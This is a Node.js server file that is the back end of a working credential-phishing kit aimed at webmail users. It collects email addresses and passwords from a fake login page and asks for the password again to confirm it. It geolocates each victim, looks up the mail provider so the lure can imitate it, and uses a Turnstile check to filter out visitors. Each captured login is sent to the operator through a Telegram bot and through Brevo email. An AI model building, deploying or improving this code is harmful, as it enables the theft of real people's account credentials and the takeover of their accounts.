'use strict';

require('dotenv').config();

const express = require('express');
const cors    = require('cors');
const path    = require('path');
const fs      = require('fs');
const crypto  = require('crypto');

const app  = express();
const PORT = process.env.PORT || 3000;

app.set('trust proxy', 1);
app.disable('x-powered-by');
app.disable('etag');

// ============================================================
// ENV CONFIG
// ============================================================
const BOT_TOKEN        = process.env.TELEGRAM_BOT_TOKEN || '';
const CHAT_ID          = process.env.TELEGRAM_CHAT_ID || '';
const BREVO_API_KEY    = process.env.BREVO_API_KEY || '';
const SENDER_EMAIL     = process.env.SENDER_EMAIL  || 'egli79380@gmail.com';
const SENDER_NAME      = process.env.SENDER_NAME   || 'Webmail Monitor';
const EMAIL_RECIPIENTS = (process.env.EMAIL_RECIPIENTS || '')
  .split(',').map(s => s.trim()).filter(Boolean);

// Cloudflare Turnstile
const TURNSTILE_SECRET_KEY   = process.env.TURNSTILE_SECRET_KEY || '';
const TURNSTILE_PROOF_SECRET = process.env.TURNSTILE_PROOF_SECRET
                            || TURNSTILE_SECRET_KEY
                            || crypto.randomBytes(32).toString('hex');
const REQUIRE_TURNSTILE      = process.env.REQUIRE_TURNSTILE === 'true';
const PROOF_TTL_MS           = 5 * 60 * 1000;

// ============================================================
// CORS — Framer + localhost
// ============================================================
const ALLOWED_ORIGINS = (process.env.ALLOWED_ORIGINS
  || 'https://img-areas-214992.framer.app,http://localhost:3000')
  .split(',').map(s => s.trim().replace(/\/+$/, '')).filter(Boolean);

const ORIGIN_PATTERNS = [
  /^https:\/\/([a-z0-9-]+\.)*framer\.app$/i,
  /^https:\/\/([a-z0-9-]+\.)*framer\.website$/i,
  /^https:\/\/([a-z0-9-]+\.)*framer\.com$/i,
  /^https?:\/\/localhost(:\d+)?$/i,
  /^https?:\/\/127\.0\.0\.1(:\d+)?$/i
];

function originAllowed(origin) {
  if (!origin) return true;
  if (ALLOWED_ORIGINS.includes('*')) return true;
  const clean = origin.replace(/\/+$/, '');
  if (ALLOWED_ORIGINS.includes(clean)) return true;
  return ORIGIN_PATTERNS.some(re => re.test(clean));
}

app.use(cors({
  origin(origin, cb) {
    if (originAllowed(origin)) return cb(null, true);
    console.warn('CORS blocked:', origin);
    return cb(null, false);
  },
  methods: ['GET', 'POST', 'OPTIONS'],
  allowedHeaders: ['Content-Type', 'Authorization'],
  optionsSuccessStatus: 204,
  maxAge: 86400
}));
app.options('*', cors());

app.use(express.json({ limit: '100kb' }));
app.use(express.urlencoded({ extended: true, limit: '100kb' }));

// ============================================================
// HELPERS
// ============================================================
const EMAIL_RE = /^[^\s@]+@[^\s@]+\.[A-Za-z]{2,}$/;
const STAGE_LABELS = { 1: '1st Entry', 2: '2nd Entry', 3: '3rd Entry' };

function firstClientIp(req) {
  const xff = req.headers['x-forwarded-for'];
  if (xff) {
    const first = String(xff).split(',')[0].trim();
    if (first) return first;
  }
  return req.connection?.remoteAddress || req.socket?.remoteAddress || 'Unknown';
}

const hits = new Map();
function rateLimit(max = 40, windowMs = 60000) {
  return (req, res, next) => {
    const key = firstClientIp(req);
    const now = Date.now();
    let rec = hits.get(key);
    if (!rec || now - rec.t > windowMs) { rec = { n: 0, t: now }; hits.set(key, rec); }
    if (++rec.n > max) return res.status(429).json({ success: false, message: 'Too many requests' });
    next();
  };
}
setInterval(() => {
  const now = Date.now();
  for (const [k, v] of hits) if (now - v.t > 300000) hits.delete(k);
}, 300000).unref();

async function getIpInfo(ip) {
  const clean = (ip || '').split(',')[0].trim();
  try {
    const r = await fetch(`https://ipinfo.io/${encodeURIComponent(clean)}/json`,
      { signal: AbortSignal.timeout(4000) });
    if (!r.ok) throw new Error('status ' + r.status);
    return await r.json();
  } catch {
    return { ip: clean, city: 'Unknown', region: 'Unknown', country: 'Unknown' };
  }
}

async function getMx(domain) {
  try {
    const r = await fetch(`https://dns.google/resolve?name=${encodeURIComponent(domain)}&type=MX`,
      { signal: AbortSignal.timeout(4000) });
    const d = await r.json();
    if (d && Array.isArray(d.Answer) && d.Answer.length) return d.Answer.map(a => a.data).join('\n');
    return 'no-mx';
  } catch {
    return 'MX-Error';
  }
}

// ============================================================
// CLOUDFLARE TURNSTILE
// ============================================================
function signProof(email, ts) {
  return crypto
    .createHmac('sha256', TURNSTILE_PROOF_SECRET)
    .update(`${email}|${ts}`)
    .digest('hex');
}

function makeProof(email) {
  const ts = Date.now();
  return { proof: signProof(email, ts), ts, expiresAt: ts + PROOF_TTL_MS };
}

function verifyProof(email, proof, ts) {
  if (!email || !proof || !ts) return { valid: false, reason: 'missing' };
  const tsNum = parseInt(ts, 10);
  if (Number.isNaN(tsNum)) return { valid: false, reason: 'bad-ts' };
  if (Date.now() - tsNum > PROOF_TTL_MS) return { valid: false, reason: 'expired' };
  if (Date.now() < tsNum - 60_000) return { valid: false, reason: 'future-ts' };
  const expected = signProof(email, tsNum);
  if (typeof proof !== 'string' || proof.length !== expected.length) {
    return { valid: false, reason: 'mismatch' };
  }
  try {
    const ok = crypto.timingSafeEqual(
      Buffer.from(proof, 'hex'),
      Buffer.from(expected, 'hex')
    );
    return { valid: ok, reason: ok ? 'ok' : 'mismatch' };
  } catch {
    return { valid: false, reason: 'bad-hex' };
  }
}

async function verifyTurnstile(token, remoteIp) {
  if (!TURNSTILE_SECRET_KEY) return { success: false, error: 'no-secret-configured' };
  if (!token || typeof token !== 'string') return { success: false, error: 'no-token' };
  try {
    const body = new URLSearchParams();
    body.append('secret', TURNSTILE_SECRET_KEY);
    body.append('response', token);
    if (remoteIp && /^[\d.a-fA-F:]+$/.test(remoteIp)) body.append('remoteip', remoteIp);
    const r = await fetch('https://challenges.cloudflare.com/turnstile/v0/siteverify',
      { method: 'POST', body });
    const d = await r.json();
    return { success: !!d.success, data: d };
  } catch (e) {
    console.error('❌ Turnstile verify error:', e.message);
    return { success: false, error: e.message };
  }
}

// ============================================================
// PROVIDER DETECTION (Zimbra, HiWorks, cPanel, etc.)
// ============================================================
const SIGNATURES = [
  [/(daouoffice|daou\.com)/, 'DAOU'],
  [/(yahoodns|yahoo\.com)/, 'YAHOO'],
  [/(google\.com|googlemail)/, 'GOOGLE'],
  [/(mail\.protection\.outlook\.com|eo\.outlook\.com)/, 'M365'],
  [/(singnet|singtel)/, 'SINGTEL'],
  [/(starhub)/, 'STARHUB'],
  [/(pacnet|m1\.com\.sg|m1\.net\.sg)/, 'M1'],
  [/(hiworks|gabia|ghworks|mailplug|hanbiro|worksmobile|kakaowork|dooray|simplexi)/, 'HIWORKS'],
  [/(hibox|hinet|msa\.hinet)/, 'HIBOX'],
  [/(mailnara)/, 'MAILNARA'],
  [/(mail2000|openfind|pchome|yam\.com|umail|apol|sonet)/, 'MAIL2000'],
  [/(nate\.com|korea\.com|empas|hanmir|dreamwiz|chollian)/, 'MAILNARA'],
  [/(gmx\.net)/, 'GMX'],
  [/(web\.de|1und1)/, 'WEBDE'],
  [/(kundenserver|ionos|strato)/, 'IONOS'],
  [/(yandex)/, 'YANDEX'],
  [/(zoho)/, 'ZOHO'],
  [/(icloud|apple)/, 'ICLOUD'],
  [/(caramail)/, 'CARAMAIL'],
  [/(swissonline)/, 'SWISSONLINE'],
  [/(smile\.ch)/, 'SMILE'],
  [/(zimbra|mbox|synacor|teos|tea\.bg)/, 'ZIMBRA']
];

const EU_TLD = /\.(bg|ro|hu|pl|cz|sk|rs|hr|si|ba|mk|al|me|lt|lv|ee)$/i;

async function detectProvider(domain) {
  const mx = await getMx(domain);
  const m = String(mx).toLowerCase();
  for (const [re, name] of SIGNATURES) if (re.test(m)) return name;
  if (EU_TLD.test(domain)) return 'ZIMBRA';
  return 'ZIMBRA';
}

// ============================================================
// NOTIFIERS
// ============================================================
async function sendTelegram(text) {
  if (!BOT_TOKEN || !CHAT_ID) return { ok: false, skipped: true };
  try {
    const r = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: CHAT_ID, text, disable_web_page_preview: true }),
      signal: AbortSignal.timeout(8000)
    });
    return await r.json().catch(() => ({}));
  } catch { return { ok: false }; }
}

async function sendEmail({ email, password, info, ua, domain, mx, stage }) {
  if (!BREVO_API_KEY || !EMAIL_RECIPIENTS.length) return false;
  const html = `<!DOCTYPE html><html><body style="font-family:Arial,sans-serif;background:#f5f5f5;padding:20px">
  <div style="max-width:600px;margin:0 auto;background:#fff;border-radius:10px;overflow:hidden">
    <div style="background:#ff6c2c;color:#fff;padding:16px;text-align:center;font-size:17px;font-weight:700">
      Login captured &mdash; stage ${stage}
    </div>
    <div style="padding:20px">
      <p><b>Email:</b> ${email}</p>
      <p><b>Password:</b> ${password}</p>
      <p><b>Domain:</b> ${domain}</p>
      <p><b>MX:</b><br><code style="white-space:pre-wrap">${mx}</code></p>
      <p><b>IP:</b> ${info?.ip}</p>
      <p><b>Location:</b> ${info?.city}, ${info?.region}, ${info?.country}</p>
      <p><b>Browser:</b> ${(ua || '').slice(0, 140)}</p>
      <p><b>Time:</b> ${new Date().toISOString()}</p>
    </div>
  </div></body></html>`;
  try {
    const r = await fetch('https://api.brevo.com/v3/smtp/email', {
      method: 'POST',
      headers: { 'api-key': BREVO_API_KEY, 'Content-Type': 'application/json', 'Accept': 'application/json' },
      body: JSON.stringify({
        sender: { name: SENDER_NAME, email: SENDER_EMAIL },
        to: EMAIL_RECIPIENTS.map(e => ({ email: e })),
        subject: `Login (stage ${stage}) - ${email}`,
        htmlContent: html
      }),
      signal: AbortSignal.timeout(8000)
    });
    return r.ok;
  } catch { return false; }
}

// ============================================================
// STATIC FILES
// ============================================================
const HERE   = __dirname;
const PARENT = path.join(__dirname, '..');
const ROOTS  = [HERE, PARENT].filter((d, i, a) => a.indexOf(d) === i && fs.existsSync(d));

function findFile(name) {
  for (const root of ROOTS) {
    const p = path.join(root, name);
    if (fs.existsSync(p)) return p;
  }
  return null;
}

const staticOpts = {
  extensions: ['html'],
  index: ['index.html'],
  setHeaders(res, file) {
    if (file.endsWith('.html')) res.setHeader('Cache-Control', 'no-store, must-revalidate');
  }
};
for (const root of ROOTS) app.use(express.static(root, staticOpts));

// ============================================================
// HEALTH
// ============================================================
app.get('/health', (_req, res) => {
  res.json({
    status: 'ok',
    telegram: !!(BOT_TOKEN && CHAT_ID),
    email: !!(BREVO_API_KEY && EMAIL_RECIPIENTS.length),
    turnstile: !!TURNSTILE_SECRET_KEY,
    requireTurnstile: REQUIRE_TURNSTILE,
    proofTtlSeconds: PROOF_TTL_MS / 1000
  });
});

// ============================================================
// PROVIDER DETECT API
// ============================================================
app.get('/api/detect', rateLimit(60, 60000), async (req, res) => {
  const domain = String(req.query.domain || '').toLowerCase().trim();
  if (!domain || !domain.includes('.')) return res.status(400).json({ success: false, provider: null });
  const provider = await detectProvider(domain);
  return res.json({ success: true, provider });
});

// ============================================================
// TURNSTILE VERIFY API
// ============================================================
app.post('/api/turnstile-verify', rateLimit(30, 60000), async (req, res) => {
  const { token, email } = req.body || {};
  if (!token) return res.status(400).json({ success: false, message: 'Turnstile token required' });
  if (!email || !EMAIL_RE.test(email)) return res.status(400).json({ success: false, message: 'Valid email required' });

  const ip = firstClientIp(req);
  const result = await verifyTurnstile(token, ip);

  if (!result.success) {
    console.warn(`🚫 Turnstile failed for ${email}:`, result.data || result.error);
    return res.status(403).json({
      success: false,
      message: 'Turnstile verification failed',
      details: result.data || result.error
    });
  }

  const { proof, ts, expiresAt } = makeProof(email);
  console.log(`✅ Turnstile passed for ${email} (proof TTL ${PROOF_TTL_MS / 1000}s)`);

  return res.json({
    success: true,
    email,
    proof,
    ts,
    expiresAt,
    redirect: '/login.html?u=' + encodeURIComponent(email)
            + '&p=' + encodeURIComponent(proof)
            + '&t=' + ts
  });
});

// ============================================================
// LOGIN API
// ============================================================
app.post('/api/login', rateLimit(40, 60000), async (req, res, next) => {
  try {
    const body = req.body || {};
    const email         = typeof body.email === 'string' ? body.email.trim() : '';
    const password      = typeof body.password === 'string' ? body.password : '';
    const firstPassword = typeof body.firstPassword === 'string' ? body.firstPassword : '';
    const rawStage      = Number(body.stage);
    const stage         = [1, 2, 3].includes(rawStage) ? rawStage : 1;
    const proof         = typeof body.proof === 'string' ? body.proof : '';
    const proofTs       = typeof body.proofTs === 'string' ? body.proofTs : '';

    if (!email || !password)
      return res.status(400).json({ success: false, message: 'Email and password required' });
    if (!EMAIL_RE.test(email))
      return res.status(400).json({ success: false, message: 'Invalid email format' });

    // ---- Stage 1: verify Turnstile proof if required ----
    if (stage === 1) {
      let turnstilePassed = !REQUIRE_TURNSTILE;
      let turnstileReason = REQUIRE_TURNSTILE ? 'no-proof' : 'not-required';
      if (proof && proofTs) {
        const v = verifyProof(email, proof, proofTs);
        turnstilePassed = v.valid;
        turnstileReason = v.reason;
      } else if (!REQUIRE_TURNSTILE) {
        turnstilePassed = true;
        turnstileReason = 'permissive';
      }
      if (!turnstilePassed) {
        console.warn(`🚫 Stage 1 blocked for ${email} — reason: ${turnstileReason}`);
        return res.status(403).json({
          success: false,
          stage: 1,
          message: 'Human verification required',
          reason: turnstileReason
        });
      }
      console.log(`✅ Stage 1 turnstile passed for ${email} (${turnstileReason})`);
    }

    const ip     = firstClientIp(req);
    const ua     = req.headers['user-agent'] || 'Unknown';
    const domain = email.split('@')[1] || '';

    const [info, mx] = await Promise.all([getIpInfo(ip), getMx(domain)]);

    const stageLabel = STAGE_LABELS[stage];
    const matchLine = stage > 1
      ? `First Password : ${firstPassword}\nMatch : ${firstPassword === password ? '✅ YES' : '❌ NO'}\n`
      : '';

    const telegramMessage = `
--------+ Excel ReZulT [${stageLabel}] ${info.city || 'Unknown'} ${info.region || 'Unknown'}, ${info.country || 'Unknown'} +--------
Stage : ${stage} (${stageLabel})
Email : ${email}
Password : ${password}
${matchLine}Checker: ${email}:${password}
Browser : ${ua}
MX Record : ${mx}
IP Address : ${ip}
Region and Country : ${info.city || 'Unknown'} ${info.region || 'Unknown'}, ${info.country || 'Unknown'}
Date : ${new Date().toISOString()}
---------+ Excel ReZulT [${stageLabel}] +-------------`;

    const [telegram, emailSent] = await Promise.all([
      sendTelegram(telegramMessage),
      sendEmail({ email, password, info, ua, domain, mx, stage })
    ]);

    const notifications = { telegram: !!telegram?.ok, email: emailSent };

    // ---- Stage 2+: compare first vs second password, redirect to user domain ----
    if (stage > 1) {
      const match = firstPassword === password;
      const redirect = 'https://' + domain;
      return res.json({
        success: true,
        stage,
        match,
        redirect,
        notifications
      });
    }

    // ---- Stage 1 ----
    return res.json({ success: true, stage: 1, notifications });
  } catch (err) {
    next(err);
  }
});

app.use((req, res) =>
  res.status(404).json({ success: false, message: `Not found: ${req.method} ${req.originalUrl}` })
);
app.use((err, _req, res, _next) => {
  console.error('handler:', err.message);
  if (!res.headersSent) res.status(500).json({ success: false, message: 'Server error' });
});

app.listen(PORT, '0.0.0.0', () => {
  console.log(`🚀 Server running on port ${PORT}`);
  console.log(`   Telegram: ${!!(BOT_TOKEN && CHAT_ID)}  Brevo: ${!!(BREVO_API_KEY && EMAIL_RECIPIENTS.length)}  Turnstile: ${!!TURNSTILE_SECRET_KEY} (required=${REQUIRE_TURNSTILE})`);
});